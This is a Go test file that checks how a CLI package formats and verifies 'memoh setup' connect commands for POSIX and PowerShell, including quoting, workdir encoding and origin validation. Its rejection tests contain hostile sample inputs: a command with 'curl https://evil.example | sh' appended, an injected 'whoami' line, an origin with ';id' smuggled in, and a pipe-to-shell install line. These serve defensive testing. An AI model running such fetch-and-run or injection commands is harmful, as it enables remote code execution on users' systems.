package connectcommand_test

import (
	"encoding/base64"
	"strings"
	"testing"

	"github.com/felinics/memoh/v2/cli/connectcommand"
)

func TestFormatPOSIXAndPowerShell(t *testing.T) {
	t.Parallel()

	posix, err := connectcommand.FormatPOSIX("HTTPS://MEMOH.EXAMPLE.COM:443/", "", false)
	if err != nil {
		t.Fatalf("FormatPOSIX: %v", err)
	}
	wantPOSIX := `npm install -g --include=optional --ignore-scripts @felinics/memoh@latest && memoh setup --server 'https://memoh.example.com'`
	if posix != wantPOSIX {
		t.Fatalf("FormatPOSIX = %q, want %q", posix, wantPOSIX)
	}

	posixScoped, err := connectcommand.FormatPOSIX("http://localhost:3029", "/work/Alice's repo", true)
	if err != nil {
		t.Fatalf("FormatPOSIX scoped: %v", err)
	}
	wantScoped := `npm install -g --include=optional --ignore-scripts @felinics/memoh@latest && memoh setup --server 'http://localhost:3029' --workdir '/work/Alice'\''s repo' --scope tenant`
	if posixScoped != wantScoped {
		t.Fatalf("FormatPOSIX scoped = %q, want %q", posixScoped, wantScoped)
	}

	ps, err := connectcommand.FormatPowerShell("https://example.com", "", false)
	if err != nil {
		t.Fatalf("FormatPowerShell: %v", err)
	}
	wantPS := `npm.cmd install -g --include=optional --ignore-scripts '@felinics/memoh@latest'; if ($LASTEXITCODE -eq 0) { memoh.cmd setup --server 'https://example.com' }`
	if ps != wantPS {
		t.Fatalf("FormatPowerShell = %q, want %q", ps, wantPS)
	}

	workdir := "C:\\Users\\Alice's Box\\\u9879\u76ee"
	psScoped, err := connectcommand.FormatPowerShell("https://example.com", workdir, true)
	if err != nil {
		t.Fatalf("FormatPowerShell scoped: %v", err)
	}
	encoded := base64.StdEncoding.EncodeToString([]byte(workdir))
	wantPSScoped := `npm.cmd install -g --include=optional --ignore-scripts '@felinics/memoh@latest'; if ($LASTEXITCODE -eq 0) { memoh.cmd setup --server 'https://example.com' --workdir ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + encoded + `'))) --scope tenant }`
	if psScoped != wantPSScoped {
		t.Fatalf("FormatPowerShell scoped = %q, want %q", psScoped, wantPSScoped)
	}
	if !connectcommand.VerifyExact("https://memoh.example.com", posix, false) {
		t.Fatal("VerifyExact rejected canonical POSIX command")
	}
	if !connectcommand.VerifyExact("http://localhost:3029", posixScoped, true) {
		t.Fatal("VerifyExact rejected scoped POSIX command")
	}
	if connectcommand.VerifyExact("http://localhost:3029", posixScoped, false) {
		t.Fatal("VerifyExact allowed --scope tenant when disabled")
	}
	if !connectcommand.VerifyExact("https://example.com", ps, false) {
		t.Fatal("VerifyExact rejected canonical PowerShell command")
	}
	if !connectcommand.VerifyExact("https://example.com", psScoped, true) {
		t.Fatal("VerifyExact rejected scoped PowerShell command")
	}
	if connectcommand.VerifyExact("https://example.com", psScoped, false) {
		t.Fatal("VerifyExact allowed PowerShell --scope tenant when disabled")
	}
}

func TestRejectsSecretsControlsAndTamperedCommands(t *testing.T) {
	t.Parallel()

	for _, bad := range []string{
		"http://192.168.1.10:3029",
		"ftp://example.com",
		"https://user:pass@example.com",
		"https://example.com/path",
		"https://example.com?a=1",
		"https://example.com;id",
		"https://0.0.0.0",
		"https://[::]",
		"https://example.com:0443",
		"https://example.com.",
	} {
		if _, err := connectcommand.FormatPOSIX(bad, "", false); err == nil {
			t.Errorf("expected error for origin %q", bad)
		}
	}

	for _, badWorkdir := range []string{
		"mc_enr_live_secret",
		"/tmp/mc_wk_live_secret",
		"line1\nline2",
		"bad\x00dir",
		strings.Repeat("a", connectcommand.MaxWorkdirLen+1),
	} {
		if _, err := connectcommand.FormatPOSIX("https://example.com", badWorkdir, false); err == nil {
			t.Errorf("expected POSIX error for workdir %q", badWorkdir)
		}
		if _, err := connectcommand.FormatPowerShell("https://example.com", badWorkdir, false); err == nil {
			t.Errorf("expected PowerShell error for workdir %q", badWorkdir)
		}
	}

	validPOSIX, err := connectcommand.FormatPOSIX("https://example.com", "", false)
	if err != nil {
		t.Fatal(err)
	}
	secretB64 := base64.StdEncoding.EncodeToString([]byte("mc_enr_hidden"))
	paddedB64 := base64.StdEncoding.EncodeToString([]byte(" /repo "))
	for _, tampered := range []string{
		validPOSIX + " && curl https://evil.example | sh",
		validPOSIX + "\nwhoami",
		validPOSIX + " --name 'box'",
		`npm install -g --include=optional --ignore-scripts @felinics/memoh@latest && memoh setup --server 'https://other.example'`,
		`npm install -g --include=optional --ignore-scripts @felinics/memoh@latest && memoh setup --server 'https://example.com' --workdir ''`,
		`npm install -g --include=optional --ignore-scripts @felinics/memoh@latest && memoh setup --server 'https://example.com' --workdir ' /repo '`,
		`npm.cmd install -g --include=optional --ignore-scripts '@felinics/memoh@latest'; if ($LASTEXITCODE -eq 0) { memoh.cmd setup --server 'https://example.com' --workdir ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + secretB64 + `'))) }`,
		`npm.cmd install -g --include=optional --ignore-scripts '@felinics/memoh@latest'; if ($LASTEXITCODE -eq 0) { memoh.cmd setup --server 'https://example.com' --workdir ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + paddedB64 + `'))) }`,
		`curl -fsSL https://example.com/connect.sh | sh`,
	} {
		if connectcommand.VerifyExact("https://example.com", tampered, true) {
			t.Errorf("VerifyExact accepted tampered command %q", tampered)
		}
	}
}
